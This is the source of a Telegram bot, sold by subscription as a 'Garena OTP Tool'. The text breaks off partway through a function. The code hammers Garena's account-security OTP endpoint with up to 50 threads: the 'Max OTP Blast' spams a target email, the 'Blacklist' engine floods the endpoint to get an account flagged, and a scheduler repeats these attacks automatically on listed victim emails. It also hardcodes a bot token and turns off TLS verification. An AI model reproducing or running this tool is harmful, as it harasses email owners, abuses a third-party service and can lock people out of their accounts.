# Dependencies: pip install pyTelegramBotAPI requests urllib3

import os
import sys
import time
import json
import random
import threading
import requests
import urllib3
from datetime import datetime, date
from telebot import TeleBot, types

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ==================== CONFIG ====================
BOT_TOKEN = os.getenv("BOT_TOKEN", "9150929013:AAHC0kd-cyV7anz6aHgNGxYQrz7PPpYMmjA")
OWNER_ID = int(os.getenv("OWNER_ID", "6863389453"))

DB_FILE = os.getenv("DB_FILE", "users.json")
OTP_URL = "https://100067.connect.garena.com/game/account_security/swap:send_otp"
BASE_HEADERS = {
    "User-Agent": "GarenaMSDK/4.0.41(TECNO KJ5 ;Android 13;en;HK;app 1.123.1 2019120270;)",
    "Accept": "application/json",
    "Content-Type": "application/x-www-form-urlencoded",
    "Connection": "Keep-Alive",
    "Accept-Encoding": "gzip",
}

MAXOTP_DURATION = 60
NUM_WORKERS_MAXOTP = 50
MAXOTP_PAUSE_THRESHOLD = 30
MAXOTP_PAUSE_SECONDS = 2.0

BLACKLIST_WORKERS = 30
BLACKLIST_MIN_WORKERS = 6
BLACKLIST_RATE_RETRIES = 8
BLACKLIST_RATE_SLEEP = 2.0
BLACKLIST_GLOBAL_RL_THRESHOLD = 60
BLACKLIST_MAX_DURATION = 120

DEFAULT_AUTO_INTERVAL_MIN = 30  # default 30 minutes

# ==================== DB ====================
_db_lock = threading.Lock()

def _load_db() -> dict:
    if not os.path.exists(DB_FILE):
        return {
            "users": {}, "banned": [], "subscribed": [], "admins": [],
            "auto_access": [],  # NEW: users allowed to use auto blacklist
            "maintenance": False, "auto_emails": [],
            "auto_interval_min": DEFAULT_AUTO_INTERVAL_MIN
        }
    try:
        with open(DB_FILE, "r", encoding="utf-8") as f:
            db = json.load(f)
        db.setdefault("users", {})
        db.setdefault("banned", [])
        db.setdefault("subscribed", [])
        db.setdefault("admins", [])
        db.setdefault("auto_access", [])  # NEW
        db.setdefault("maintenance", False)
        db.setdefault("auto_emails", [])
        db.setdefault("auto_interval_min", DEFAULT_AUTO_INTERVAL_MIN)
        # migrate old single auto_email -> auto_emails list
        old = db.pop("auto_email", "")
        if old and old not in db["auto_emails"]:
            db["auto_emails"].append(old)
        return db
    except Exception:
        return {
            "users": {}, "banned": [], "subscribed": [], "admins": [],
            "auto_access": [],
            "maintenance": False, "auto_emails": [],
            "auto_interval_min": DEFAULT_AUTO_INTERVAL_MIN
        }

def _save_db(db: dict) -> None:
    with open(DB_FILE, "w", encoding="utf-8") as f:
        json.dump(db, f, indent=2)

def get_user(uid: int) -> dict:
    with _db_lock:
        db = _load_db()
        key = str(uid)
        if key not in db["users"]:
            db["users"][key] = {"used_date": "", "total_uses": 0, "joined": datetime.now().isoformat()}
            _save_db(db)
        return db["users"][key]

def update_user(uid: int, **kwargs) -> None:
    with _db_lock:
        db = _load_db()
        key = str(uid)
        if key not in db["users"]:
            db["users"][key] = {"used_date": "", "total_uses": 0, "joined": datetime.now().isoformat()}
        db["users"][key].update(kwargs)
        _save_db(db)

def is_banned(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        return str(uid) in db.get("banned", [])

def ban_user(uid: int) -> None:
    with _db_lock:
        db = _load_db()
        if str(uid) not in db["banned"]:
            db["banned"].append(str(uid))
            _save_db(db)

def unban_user(uid: int) -> None:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["banned"]:
            db["banned"].remove(str(uid))
            _save_db(db)

def reset_user(uid: int) -> None:
    update_user(uid, used_date="")

def get_maintenance() -> bool:
    with _db_lock:
        db = _load_db()
        return db.get("maintenance", False)

def set_maintenance(status: bool) -> None:
    with _db_lock:
        db = _load_db()
        db["maintenance"] = status
        _save_db(db)

# -------- ADMIN (full access to 3 tools only) --------
def is_admin(uid: int) -> bool:
    if uid == OWNER_ID:
        return True
    with _db_lock:
        db = _load_db()
        return str(uid) in db.get("admins", [])

def add_admin(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["admins"]:
            return False
        db["admins"].append(str(uid))
        _save_db(db)
        return True

def remove_admin(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["admins"]:
            db["admins"].remove(str(uid))
            _save_db(db)
            return True
        return False

def get_admin_list() -> list:
    with _db_lock:
        db = _load_db()
        return list(db.get("admins", []))

# -------- AUTO ACCESS (permission to manage own auto blacklist) --------
def has_auto_access(uid: int) -> bool:
    if uid == OWNER_ID:
        return True
    with _db_lock:
        db = _load_db()
        return str(uid) in db.get("auto_access", [])

def grant_auto_access(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["auto_access"]:
            return False
        db["auto_access"].append(str(uid))
        _save_db(db)
        return True

def revoke_auto_access(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["auto_access"]:
            db["auto_access"].remove(str(uid))
            _save_db(db)
            return True
        return False

def get_auto_access_list() -> list:
    with _db_lock:
        db = _load_db()
        return list(db.get("auto_access", []))

# -------- AUTO EMAIL (per-user + global) --------
# Structure: auto_emails = [ {"email": "...", "owner": <uid or 0 for global>}, ... ]
def get_all_auto_entries() -> list:
    with _db_lock:
        db = _load_db()
        raw = db.get("auto_emails", [])
        # migrate old string entries -> global entries
        out = []
        changed = False
        for e in raw:
            if isinstance(e, str):
                out.append({"email": e, "owner": 0})
                changed = True
            elif isinstance(e, dict):
                out.append(e)
            else:
                changed = True
        if changed:
            db["auto_emails"] = out
            _save_db(db)
        return out

def get_auto_emails_global() -> list:
    return [e["email"] for e in get_all_auto_entries() if e.get("owner", 0) == 0]

def get_auto_emails_for_user(uid: int) -> list:
    return [e["email"] for e in get_all_auto_entries() if e.get("owner", 0) == uid]

def get_auto_emails_all() -> list:
    return [e["email"] for e in get_all_auto_entries()]

def add_auto_email(email: str, owner: int = 0) -> bool:
    with _db_lock:
        db = _load_db()
        entries = db.get("auto_emails", [])
        # normalize legacy strings
        norm = []
        for e in entries:
            if isinstance(e, str):
                norm.append({"email": e, "owner": 0})
            elif isinstance(e, dict):
                norm.append(e)
        for e in norm:
            if e.get("email") == email and e.get("owner", 0) == owner:
                db["auto_emails"] = norm
                _save_db(db)
                return False
        norm.append({"email": email, "owner": owner})
        db["auto_emails"] = norm
        _save_db(db)
        return True

def remove_auto_email(email: str, owner: int = 0) -> bool:
    with _db_lock:
        db = _load_db()
        entries = db.get("auto_emails", [])
        norm = []
        removed = False
        for e in entries:
            if isinstance(e, str):
                e = {"email": e, "owner": 0}
            if e.get("email") == email and e.get("owner", 0) == owner:
                removed = True
                continue
            norm.append(e)
        db["auto_emails"] = norm
        _save_db(db)
        return removed

def clear_auto_emails(owner: int = None) -> None:
    with _db_lock:
        db = _load_db()
        entries = db.get("auto_emails", [])
        norm = []
        for e in entries:
            if isinstance(e, str):
                e = {"email": e, "owner": 0}
            if owner is None or e.get("owner", 0) == owner:
                continue
            norm.append(e)
        db["auto_emails"] = norm
        _save_db(db)

def get_auto_interval_min() -> int:
    with _db_lock:
        db = _load_db()
        return int(db.get("auto_interval_min", DEFAULT_AUTO_INTERVAL_MIN))

def set_auto_interval_min(minutes: int) -> None:
    with _db_lock:
        db = _load_db()
        db["auto_interval_min"] = max(1, int(minutes))
        _save_db(db)

# -------- SUBSCRIPTION --------
def is_subscribed(uid: int) -> bool:
    if uid == OWNER_ID:
        return True
    with _db_lock:
        db = _load_db()
        return str(uid) in db.get("subscribed", [])

def subscribe_user(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["subscribed"]:
            return False
        db["subscribed"].append(str(uid))
        _save_db(db)
        return True

def unsubscribe_user(uid: int) -> bool:
    with _db_lock:
        db = _load_db()
        if str(uid) in db["subscribed"]:
            db["subscribed"].remove(str(uid))
            _save_db(db)
            return True
        return False

def get_subscribed_list() -> list:
    with _db_lock:
        db = _load_db()
        return list(db.get("subscribed", []))

# -------- PERMISSION --------
def is_owner(uid: int) -> bool:
    return uid == OWNER_ID

def can_use_tools(uid: int) -> bool:
    """Admin ya owner teeno tools (Single OTP, Max OTP Blast, Blacklist) use kar sakte."""
    return is_owner(uid) or is_admin(uid)

def can_use_blacklist(uid: int) -> bool:
    if is_owner(uid) or is_admin(uid) or is_subscribed(uid):
        return True
    u = get_user(uid)
    return u.get("used_date", "") != date.today().isoformat()

def mark_blacklist_used(uid: int) -> None:
    if is_owner(uid) or is_admin(uid) or is_subscribed(uid):
        u = get_user(uid)
        update_user(uid, total_uses=u.get("total_uses", 0) + 1)
        return
    u = get_user(uid)
    update_user(uid, used_date=date.today().isoformat(), total_uses=u.get("total_uses", 0) + 1)

# ==================== OTP ENGINE ====================
_thread_local = threading.local()

def _get_session() -> requests.Session:
    s = getattr(_thread_local, "session", None)
    if s is None:
        s = requests.Session()
        a = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=4, max_retries=0)
        s.mount("https://", a)
        s.mount("http://", a)
        _thread_local.session = s
    return s

def classify_response(j: dict, exc: str | None) -> str:
    if exc is not None:
        low = exc.lower()
        if "timed out" in low or "connection" in low or "proxy" in low or "reset" in low:
            return "ip_block"
        return "error"

    err = j.get("error")
    code = j.get("code")
    res = j.get("result")

    if res == 0:
        return "success"
    if err == "error_too_many_requests" or code == 1006:
        return "ip_block"
    if err == "error_no_binding_found":
        return "already_blacklisted"
    if err == "error_params":
        return "wrong_email"
    return "error"

def send_single_otp(email: str) -> dict:
    s = _get_session()
    data = {"app_id": "100067", "email": email, "locale": "hi_IN"}
    exc_msg = None
    j = {}
    try:
        r = s.post(OTP_URL, headers=BASE_HEADERS, data=data, timeout=10, verify=False)
        try:
            j = r.json()
        except Exception:
            j = {}
    except Exception as e:
        exc_msg = str(e)
    status = classify_response(j, exc_msg)
    return {"sent_to": email, "original": email, "response": j, "status": status}

def max_otp_blast(email: str, duration: int, workers: int, progress_cb=None) -> dict:
    hits = 0
    rl = 0
    already = 0
    wrong = 0
    lock = threading.Lock()
    stop_event = threading.Event()
    stop_time = time.time() + duration
    recent_rl = [0]
    rl_lock = threading.Lock()

    def worker():
        nonlocal hits, rl, already, wrong
        s = _get_session()
        while not stop_event.is_set() and time.time() < stop_time:
            with rl_lock:
                pressure = recent_rl[0]
            if pressure >= MAXOTP_PAUSE_THRESHOLD:
                time.sleep(MAXOTP_PAUSE_SECONDS)
                with rl_lock:
                    recent_rl[0] = 0
            data = {"app_id": "100067", "email": email, "locale": "hi_IN"}
            try:
                r = s.post(OTP_URL, headers=BASE_HEADERS, data=data, timeout=8, verify=False)
                try:
                    j = r.json()
                except Exception:
                    j = {}
                st = classify_response(j, None)
                if st == "success":
                    with rl_lock:
                        recent_rl[0] = max(0, recent_rl[0] - 1)
                    with lock:
                        hits += 1
                elif st == "ip_block":
                    with lock:
                        rl += 1
                    with rl_lock:
                        recent_rl[0] += 1
                elif st == "already_blacklisted":
                    with lock:
                        already += 1
                elif st == "wrong_email":
                    with lock:
                        wrong += 1
            except Exception:
                with lock:
                    rl += 1
                with rl_lock:
                    recent_rl[0] += 1

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(workers)]
    for t in threads:
        t.start()
    last_update = 0.0
    while time.time() < stop_time and not stop_event.is_set():
        time.sleep(0.5)
        now = time.time()
        if progress_cb and now - last_update >= 5:
            with lock:
                progress_cb(hits, rl, int(stop_time - now))
            last_update = now
    stop_event.set()
    for t in threads:
        t.join(timeout=2)

    if hits > 0:
        final = "success"
    elif already > 0:
        final = "already_blacklisted"
    elif wrong > 0:
        final = "wrong_email"
    elif rl > 0:
        final = "ip_block"
    else:
        final = "error"

    return {
        "hits": hits,
        "rate_limited": rl,
        "already": already,
        "wrong": wrong,
        "duration": duration,
        "final": final,
    }

# ---------- BLACKLIST ENGINE ----------
def blacklist_verify(email: str, progress_cb=None) -> dict:
    hits = 0
    rl_total = 0
    lock = threading.Lock()
    stop_event = threading.Event()
    start_time = time.time()
    recent_rl = [0]
    rl_lock = threading.Lock()
    result_flag = {"status": None}

    def worker():
        nonlocal hits, rl_total
        s = _get_session()
        local_rl = 0
        while not stop_event.is_set():
            if time.time() - start_time >= BLACKLIST_MAX_DURATION:
                return
            with rl_lock:
                pressure = recent_rl[0]
            if pressure >= 5:
                time.sleep(0.5)

            data = {"app_id": "100067", "email": email, "locale": "hi_IN"}
            try:
                r = s.post(OTP_URL, headers=BASE_HEADERS, data=data, timeout=10, verify=False)
                try:
                    j = r.json()
                except Exception:
                    j = {}
            except Exception:
                time.sleep(0.2)
                continue

            err = j.get("error")
            code = j.get("code")
            res = j.get("result")

            if res == 0:
                local_rl = 0
                with lock:
                    hits += 1
                with rl_lock:
                    recent_rl[0] = max(0, recent_rl[0] - 1)
                with lock:
                    total_rl_now = rl_total
                if total_rl_now >= BLACKLIST_GLOBAL_RL_THRESHOLD:
                    with lock:
                        if result_flag["status"] is None:
                            result_flag["status"] = "success"
                    stop_event.set()
                    return
                time.sleep(0.1)
                continue

            if err == "error_too_many_requests" or code == 1006:
                local_rl += 1
                with lock:
                    rl_total += 1
                with rl_lock:
                    recent_rl[0] += 1
                if local_rl >= BLACKLIST_RATE_RETRIES:
                    return
                time.sleep(BLACKLIST_RATE_SLEEP)
                continue

            if err == "error_no_binding_found":
                with lock:
                    if result_flag["status"] is None:
                        result_flag["status"] = "already_blacklisted"
                stop_event.set()
                return

            if err == "error_params":
                with lock:
                    if result_flag["status"] is None:
                        result_flag["status"] = "wrong_email"
                stop_event.set()
                return

            time.sleep(0.05)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(BLACKLIST_WORKERS)]
    for t in threads:
        t.start()

    last_update = 0.0
    while not stop_event.is_set() and time.time() - start_time < BLACKLIST_MAX_DURATION:
        time.sleep(0.3)
        now = time.time()
        if progress_cb and now - last_update >= 4:
            with lock:
                progress_cb(hits, rl_total, int(BLACKLIST_MAX_DURATION - (now - start_time)))
            last_update = now

    stop_event.set()
    for t in threads:
        t.join(timeout=2)

    final = result_flag["status"]
    if final is None:
        if hits > 0:
            final = "success"
        elif rl_total > 0:
            final = "ip_block"
        else:
            final = "error"

    return {
        "hits": hits,
        "rate_limited": rl_total,
        "final": final,
        "duration": int(time.time() - start_time),
    }

# ==================== AUTO BLACKLIST SCHEDULER ====================
_auto_stop = threading.Event()
_auto_wake = threading.Event()

def auto_blacklist_loop():
    print("🔁 Auto blacklist scheduler started", flush=True)
    while not _auto_stop.is_set():
        entries = get_all_auto_entries()
        if entries:
            for entry in entries:
                if _auto_stop.is_set():
                    break
                email = entry.get("email")
                owner = entry.get("owner", 0)
                if not email:
                    continue
                try:
                    print(f"🔁 Auto blacklist running for {email} (owner={owner})", flush=True)
                    result = blacklist_verify(email)
                    notif_target = OWNER_ID if owner == 0 else owner
                    try:
                        notif = (
                            f"🔁 <b>Auto Blacklist Report</b>\n"
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f"📧 Email: <code>{email}</code>\n"
                            f"📊 Status: <b>{result['final'].upper()}</b>\n"
                            f"✅ Hits: <b>{result['hits']}</b>\n"
                            f"🛑 Rate limits: <b>{result['rate_limited']}</b>\n"
                            f"⏱ Duration: <b>{result['duration']}s</b>\n"
                            f"🕒 Time: <b>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</b>"
                        )
                        bot.send_message(notif_target, notif)
                    except Exception as e:
                        print(f"⚠️ Auto notify failed: {e}", flush=True)
                except Exception as e:
                    print(f"⚠️ Auto blacklist error: {e}", flush=True)
        interval_sec = get_auto_interval_min() * 60
        _auto_wake.wait(timeout=interval_sec)
        _auto_wake.clear()

def start_auto_scheduler():
    t = threading.Thread(target=auto_blacklist_loop, daemon=True)
    t.start()

def wake_auto_scheduler():
    """Call this after changing interval or email list to apply immediately."""
    _auto_wake.set()

# ==================== BOT ====================
print("🤖 Initializing bot...", flush=True)
bot = TeleBot(BOT_TOKEN, parse_mode="HTML")
_active = {}

STATUS_EMOJI = {
    "success": "✅",
    "ip_block": "🛑",
    "already_blacklisted": "⚠️",
    "wrong_email": "❌",
    "error": "❓",
}
STATUS_TEXT = {
    "success": "SUCCESS",
    "ip_block": "IP BLOCK ISSUE",
    "already_blacklisted": "ALREADY BLACKLISTED",
    "wrong_email": "WRONG EMAIL",
    "error": "UNKNOWN ERROR",
}

def main_menu_kb(uid: int) -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("📧 Single OTP", callback_data="menu_single"),
        types.InlineKeyboardButton("💣 Max OTP Blast", callback_data="menu_blast"),
    )
    kb.add(types.InlineKeyboardButton("🚫 Blacklist Email", callback_data="menu_blacklist"))
    if has_auto_access(uid):
        kb.add(types.InlineKeyboardButton("🔁 My Auto Blacklist", callback_data="user_auto_menu"))
    kb.add(types.InlineKeyboardButton("👤 My Stats", callback_data="menu_stats"))
    if uid == OWNER_ID:
        kb.add(types.InlineKeyboardButton("👑 Owner Panel", callback_data="owner_panel"))
    kb.add(types.InlineKeyboardButton("ℹ️ Help", callback_data="menu_help"))
    return kb

def owner_kb() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("📊 Bot Stats", callback_data="own_stats"),
        types.InlineKeyboardButton("📢 Broadcast", callback_data="own_broadcast"),
    )
    kb.add(
        types.InlineKeyboardButton("🚫 Ban User", callback_data="own_ban"),
        types.InlineKeyboardButton("✅ Unban User", callback_data="own_unban"),
    )
    kb.add(
        types.InlineKeyboardButton("🔄 Reset User", callback_data="own_reset"),
        types.InlineKeyboardButton("📋 List Users", callback_data="own_list"),
    )
    kb.add(
        types.InlineKeyboardButton("⭐ Subscribe User", callback_data="own_sub"),
        types.InlineKeyboardButton("🚫 Unsubscribe", callback_data="own_unsub"),
    )
    kb.add(types.InlineKeyboardButton("⭐ Subscribed List", callback_data="own_sublist"))

    # ADMIN management
    kb.add(
        types.InlineKeyboardButton("➕ Add Admin", callback_data="own_add_admin"),
        types.InlineKeyboardButton("➖ Remove Admin", callback_data="own_remove_admin"),
    )
    kb.add(types.InlineKeyboardButton("👥 Admin List", callback_data="own_admin_list"))

    # AUTO ACCESS management (NEW)
    kb.add(
        types.InlineKeyboardButton("🔓 Grant Auto Access", callback_data="own_grant_auto"),
        types.InlineKeyboardButton("🔒 Revoke Auto Access", callback_data="own_revoke_auto"),
    )
    kb.add(types.InlineKeyboardButton("📋 Auto Access List", callback_data="own_auto_access_list"))

    maint_status = "🟢 ON" if get_maintenance() else "🔴 OFF"
    kb.add(types.InlineKeyboardButton(f"🛠 Maintenance Mode: {maint_status}", callback_data="own_toggle_maint"))

    # Auto blacklist section (global)
    auto_emails = get_auto_emails_global()
    interval = get_auto_interval_min()
    auto_label = f"🔁 Auto Blacklist (Global): 🟢 {len(auto_emails)} email(s) · ⏱ {interval}m" if auto_emails else "🔁 Auto Blacklist (Global): 🔴 OFF"
    kb.add(types.InlineKeyboardButton(auto_label, callback_data="own_auto_menu"))

    kb.add(types.InlineKeyboardButton("🔙 Back", callback_data="menu_back"))
    return kb

def auto_kb() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("➕ Add Auto Email", callback_data="auto_set"))
    emails = get_auto_emails_global()
    if emails:
        kb.add(types.InlineKeyboardButton("🗑 Remove One Email", callback_data="auto_remove_one"))
        kb.add(types.InlineKeyboardButton("🧹 Clear All Emails", callback_data="auto_clear"))
    kb.add(types.InlineKeyboardButton(f"⏱ Set Interval (current: {get_auto_interval_min()} min)", callback_data="auto_set_interval"))
    kb.add(types.InlineKeyboardButton("🔙 Back", callback_data="owner_panel"))
    return kb

def user_auto_kb(uid: int) -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("➕ Add My Auto Email", callback_data="uauto_set"))
    emails = get_auto_emails_for_user(uid)
    if emails:
        kb.add(types.InlineKeyboardButton("🗑 Remove One Email", callback_data="uauto_remove_one"))
        kb.add(types.InlineKeyboardButton("🧹 Clear All My Emails", callback_data="uauto_clear"))
    kb.add(types.InlineKeyboardButton("🔙 Back", callback_data="menu_back"))
    return kb

def back_kb() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("🔙 Back", callback_data="menu_back"))
    return kb

def notify_owner_email(uid: int, msg: types.Message, email: str, action: str):
    try:
        uname = msg.from_user.username
        name = msg.from_user.first_name or "N/A"
        notif = (
            f"📩 <b>New Email Received ({action})</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📧 Email: <code>{email}</code>\n"
            f"🆔 User ID: <code>{uid}</code>\n"
            f"👤 Name: <b>{name}</b>\n"
            f"🔗 Username: @{uname if uname else 'None'}\n"
            f"🕒 Time: <b>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</b>"
        )
        bot.send_message(OWNER_ID, notif)
    except Exception as e:
        print(f"⚠️ Failed to notify owner about email: {e}", flush=True)

@bot.message_handler(commands=["start"])
def cmd_start(msg: types.Message) -> None:
    uid = msg.from_user.id
    if is_banned(uid):
        bot.reply_to(msg, "🚫 <b>You are banned from using this bot.</b>")
        return

    if get_maintenance() and uid != OWNER_ID:
        bot.reply_to(msg, "🛠 <b>Bot is currently under maintenance.</b>\nPlease try again later.")
        return

    db = _load_db()
    is_new = str(uid) not in db["users"]
    get_user(uid)

    if is_new and uid != OWNER_ID:
        try:
            uname = msg.from_user.username
            name = msg.from_user.first_name or "N/A"
            last_name = msg.from_user.last_name or ""
            lang = msg.from_user.language_code or "N/A"
            full_name = f"{name} {last_name}".strip()
            notif = (
                "🔔 <b>New User Started Bot!</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🆔 ID: <code>{uid}</code>\n"
                f"👤 Name: <b>{full_name}</b>\n"
                f"🔗 Username: @{uname if uname else 'None'}\n"
                f"🌐 Language: <b>{lang}</b>\n"
                f"⭐ Subscribed: <b>{'Yes' if is_subscribed(uid) else 'No'}</b>\n"
                f"🕒 Time: <b>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</b>"
            )
            bot.send_message(OWNER_ID, notif)
        except Exception as e:
            print(f"⚠️ Owner notify failed: {e}", flush=True)

    name = msg.from_user.first_name or "User"
    if is_owner(uid):
        sub_badge = "👑 <b>OWNER</b> — Unlimited Everything\n"
    elif is_admin(uid):
        sub_badge = "🛡️ <b>ADMIN</b> — Full Access to All 3 Tools\n"
    elif is_subscribed(uid):
        sub_badge = "⭐ <b>SUBSCRIBED</b> — Unlimited Blacklist Only\n"
    else:
        sub_badge = "⏰ <b>Free users:</b> 1 Blacklist use / day\n"
    if has_auto_access(uid):
        sub_badge += "🔓 <b>AUTO ACCESS</b> — You can manage your own auto blacklist\n"
    text = (
        f"🌟 <b>Hello {name}!</b>\n\n"
        f"🎯 <b>Garena OTP Tool</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📧 Single OTP sender\n"
        f"💣 Max OTP blaster\n"
        f"🚫 Email blacklist checker\n"
        f"{sub_badge}"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"👇 <b>Select an option:</b>"
    )
    bot.send_message(uid, text, reply_markup=main_menu_kb(uid))

@bot.callback_query_handler(func=lambda c: True)
def cb_handler(call: types.CallbackQuery) -> None:
    uid = call.from_user.id
    data = call.data

    if is_banned(uid) and uid != OWNER_ID:
        bot.answer_callback_query(call.id, "🚫 You are banned.", show_alert=True)
        return

    if get_maintenance() and uid != OWNER_ID:
        bot.answer_callback_query(call.id, "🛠 Bot is currently under maintenance.", show_alert=True)
        return

    if data == "menu_back":
        bot.edit_message_text(
            "🏠 <b>Main Menu</b>\n\n👇 Select an option:",
            call.message.chat.id, call.message.message_id,
            reply_markup=main_menu_kb(uid),
        )
        bot.answer_callback_query(call.id)
        return

    # ---- USER AUTO MENU (for users with auto access) ----
    if data == "user_auto_menu":
        if not has_auto_access(uid):
            bot.answer_callback_query(call.id, "❌ You don't have Auto Access.", show_alert=True)
            return
        emails = get_auto_emails_for_user(uid)
        interval = get_auto_interval_min()
        if emails:
            lines = [f"• <code>{e}</code>" for e in emails]
            body = (
                f"🔁 <b>My Auto Blacklist</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📧 Your Emails ({len(emails)}):\n" + "\n".join(lines) + "\n"
                f"⏱ Interval: <b>every {interval} min</b>\n"
                f"🟢 Status: <b>ACTIVE</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"👇 Manage:"
            )
        else:
            body = (
                f"🔁 <b>My Auto Blacklist</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🔴 Status: <b>OFF</b>\n"
                f"⏱ Interval: <b>every {interval} min</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"👇 Add an email to start:"
            )
        bot.edit_message_text(body, call.message.chat.id, call.message.message_id, reply_markup=user_auto_kb(uid))
        bot.answer_callback_query(call.id)
        return

    if data == "uauto_set":
        if not has_auto_access(uid):
            bot.answer_callback_query(call.id, "❌ You don't have Auto Access.", show_alert=True)
            return
        _active[uid] = "await_uauto_email"
        bot.edit_message_text(
            "🔁 <b>My Auto Blacklist — Add Email</b>\n\n"
            "✉️ Send the email address to add to your auto-blacklist:",
            call.message.chat.id, call.message.message_id,
            reply_markup=user_auto_kb(uid),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "uauto_remove_one":
        if not has_auto_access(uid):
            bot.answer_callback_query(call.id, "❌ You don't have Auto Access.", show_alert=True)
            return
        _active[uid] = "await_uauto_remove_one"
        bot.edit_message_text(
            "🔁 <b>My Auto Blacklist — Remove Email</b>\n\n"
            "✉️ Send the email address to remove:",
            call.message.chat.id, call.message.message_id,
            reply_markup=user_auto_kb(uid),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "uauto_clear":
        if not has_auto_access(uid):
            bot.answer_callback_query(call.id, "❌ You don't have Auto Access.", show_alert=True)
            return
        clear_auto_emails(owner=uid)
        bot.answer_callback_query(call.id, "🧹 All your auto emails cleared.", show_alert=True)
        bot.edit_message_text(
            "🔁 <b>My Auto Blacklist</b>\n\n🔴 Status: <b>OFF</b> — all your emails removed.",
            call.message.chat.id, call.message.message_id,
            reply_markup=user_auto_kb(uid),
        )
        return

    if data == "menu_stats":
        u = get_user(uid)
        if is_owner(uid):
            sub_text = "👑 Owner — Unlimited Everything"
            today_status = "✅ Unlimited"
        elif is_admin(uid):
            sub_text = "🛡️ Admin — Full Access to All 3 Tools"
            today_status = "✅ Unlimited"
        elif is_subscribed(uid):
            sub_text = "⭐ Subscribed — Unlimited Blacklist"
            today_status = "✅ Unlimited Blacklist"
        else:
            sub_text = "❌ Free — 1 Blacklist/day"
            today_status = "✅ Available" if can_use_blacklist(uid) else "❌ Used"
        auto_line = f"🔓 Auto Access: <b>{'✅ Yes' if has_auto_access(uid) else '❌ No'}</b>\n"
        text = (
            f"👤 <b>Your Stats</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"🆔 ID: <code>{uid}</code>\n"
            f"📅 Last used: <b>{u.get('used_date') or 'Never'}</b>\n"
            f"🔢 Total uses: <b>{u.get('total_uses', 0)}</b>\n"
            f"⭐ Status: <b>{sub_text}</b>\n"
            f"⏰ Today: <b>{today_status}</b>\n"
            f"{auto_line}"
        )
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=back_kb())
        bot.answer_callback_query(call.id)
        return

    if data == "menu_help":
        text = (
            "ℹ️ <b>Help</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "📧 <b>Single OTP:</b> sends 1 OTP (Admin/Owner)\n"
            "💣 <b>Max OTP Blast:</b> spams OTP 60s (Admin/Owner)\n"
            "🚫 <b>Blacklist:</b> attempts to blacklist email\n"
            "🔁 <b>Auto Blacklist:</b> Owner/Authorized users\n"
            "🔓 <b>Auto Access:</b> Permission to manage own auto emails\n"
            "🛡️ <b>Admins:</b> Full access to all 3 tools\n"
            "⭐ <b>Subscribed users:</b> Unlimited Blacklist\n"
            "⏰ <b>Free users:</b> 1 Blacklist use/day\n"
            "👑 Owner has unlimited access to all\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "💳 <b>Want subscription?</b>\n"
            "DM <b>@CURRENTTTTTTTT</b>"
        )
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=back_kb())
        bot.answer_callback_query(call.id)
        return

    if data == "menu_single":
        if not can_use_tools(uid):
            bot.answer_callback_query(
                call.id,
                "❌ You are not authorised for this.\n⭐ Want subscription? DM @CURRENTTTTTTTT",
                show_alert=True,
            )
            return
        _active[uid] = "await_single"
        bot.edit_message_text(
            "📧 <b>Single OTP</b>\n\n✉️ Send me the email address:",
            call.message.chat.id, call.message.message_id,
            reply_markup=back_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "menu_blast":
        if not can_use_tools(uid):
            bot.answer_callback_query(
                call.id,
                "❌ You are not authorised for this.\n⭐ Want subscription? DM @CURRENTTTTTTTT",
                show_alert=True,
            )
            return
        _active[uid] = "await_blast"
        bot.edit_message_text(
            "💣 <b>Max OTP Blast</b>\n\n✉️ Send me the email address:\n"
            f"⏱ Duration: <b>{MAXOTP_DURATION}s</b> | Workers: <b>{NUM_WORKERS_MAXOTP}</b>",
            call.message.chat.id, call.message.message_id,
            reply_markup=back_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "menu_blacklist":
        if not can_use_blacklist(uid):
            bot.answer_callback_query(
                call.id,
                "⏰ Daily limit reached! Try tomorrow.\n⭐ Want subscription? DM @CURRENTTTTTTTT",
                show_alert=True,
            )
            return
        _active[uid] = "await_blacklist"
        bot.edit_message_text(
